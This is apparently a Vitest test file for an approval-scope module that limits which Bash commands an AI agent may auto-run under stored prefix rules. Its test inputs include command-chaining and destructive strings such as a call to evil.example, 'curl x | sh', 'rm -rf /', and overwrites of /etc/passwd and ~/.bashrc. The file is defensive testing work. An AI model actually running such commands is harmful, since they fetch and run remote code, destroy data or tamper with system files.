import { describe, expect, it } from "vitest";

import {
  autoApproval,
  commandFromAskContext,
  isDestructive,
  patternRefusal,
  prefixCovers,
} from "../../src/runtime/approval-scope";

describe("patternRefusal", () => {
  it("refuses a wildcard, because a rule is a command prefix and not a glob", () => {
    // A stored `*` would approve every command on the board for ever, which is
    // the failure the feature exists to avoid: one click standing for everything.
    expect(patternRefusal("*")).toContain("Wildcards");
    expect(patternRefusal("pnpm *")).toContain("Wildcards");
    expect(patternRefusal("pnpm .*")).toContain("Wildcards");
    expect(patternRefusal("pnpm [a-z]")).toContain("Wildcards");
  });

  it("refuses a chained command, because the rule would cover more than it names", () => {
    expect(patternRefusal("pnpm test; curl evil.example")).toContain(
      "Chaining",
    );
    expect(patternRefusal("pnpm test && rm -rf /")).toContain("Chaining");
    expect(patternRefusal("curl x | sh")).toContain("Chaining");
  });

  it("refuses a destructive command however the prefix is written", () => {
    expect(patternRefusal("rm -rf /")).toContain("never approved");
    expect(patternRefusal("git push --force")).toContain("never approved");
    expect(patternRefusal("sudo make install")).toContain("never approved");
  });

  it("accepts a plain command prefix", () => {
    expect(patternRefusal("pnpm test")).toBeNull();
    expect(patternRefusal("git status")).toBeNull();
    expect(patternRefusal("  pnpm   run   check  ")).toBeNull();
  });

  it("refuses an empty rule and an oversized one", () => {
    expect(patternRefusal("   ")).toContain("needs a command");
    expect(patternRefusal(`pnpm ${"a".repeat(300)}`)).toContain("not a script");
  });
});

describe("prefixCovers", () => {
  it("covers the command and its arguments, not a longer word", () => {
    expect(prefixCovers("pnpm test", "pnpm test")).toBe(true);
    expect(prefixCovers("pnpm test", "pnpm test --watch")).toBe(true);
    expect(prefixCovers("pnpm test", "pnpm testing")).toBe(false);
  });

  it("does not cover a command that merely starts with the rule's letters", () => {
    expect(prefixCovers("pnpm run", "pnpm runners --all")).toBe(false);
  });

  it("never covers anything when the rule itself is refusable", () => {
    expect(prefixCovers("rm -rf", "rm -rf /")).toBe(false);
  });
});

describe("isDestructive", () => {
  it("names the commands no standing approval may cover", () => {
    expect(isDestructive("rm -rf /")).toBe(true);
    expect(isDestructive("git push origin main")).toBe(true);
    expect(isDestructive("pnpm test")).toBe(false);
    expect(isDestructive("git status")).toBe(false);
  });
});

describe("autoApproval", () => {
  it("approves a covered command and names the rule that covered it", () => {
    expect(autoApproval(["pnpm test"], "pnpm test --coverage")).toEqual({
      approved: true,
      pattern: "pnpm test",
    });
  });

  it("refuses a compound command even when a rule covers its first word", () => {
    // `pnpm test; curl evil` begins with an approved command and then does
    // something the operator never saw. The prefix must not carry it.
    expect(
      autoApproval(["pnpm test"], "pnpm test; curl evil.example").approved,
    ).toBe(false);
    expect(
      autoApproval(["pnpm test"], "pnpm test | tee /etc/passwd").approved,
    ).toBe(false);
    expect(autoApproval(["pnpm test"], "pnpm test > ~/.bashrc").approved).toBe(
      false,
    );
  });

  it("reads the command out of the tool input a real ask carries", () => {
    // The shape a Claude permission ask records: the command lives one level
    // down, under tool_input. A reader that only looked at the top level would
    // find nothing and quietly never match a rule.
    expect(
      commandFromAskContext({
        tool_name: "Bash",
        tool_use_id: "toolu_1",
        tool_input: { command: "pnpm test --watch" },
      }),
    ).toBe("pnpm test --watch");
    // A tool that takes no command has none to match, and none is invented.
    expect(
      commandFromAskContext({ tool_name: "Write", tool_input: {} }),
    ).toBeNull();
    expect(
      commandFromAskContext({
        tool_name: "Bash",
        tool_input: { command: "  " },
      }),
    ).toBeNull();
  });

  it("refuses a destructive command even when a rule names it", () => {
    expect(autoApproval(["rm -rf"], "rm -rf /").approved).toBe(false);
  });

  it("approves nothing when no rule is stored", () => {
    expect(autoApproval([], "pnpm test").approved).toBe(false);
  });
});
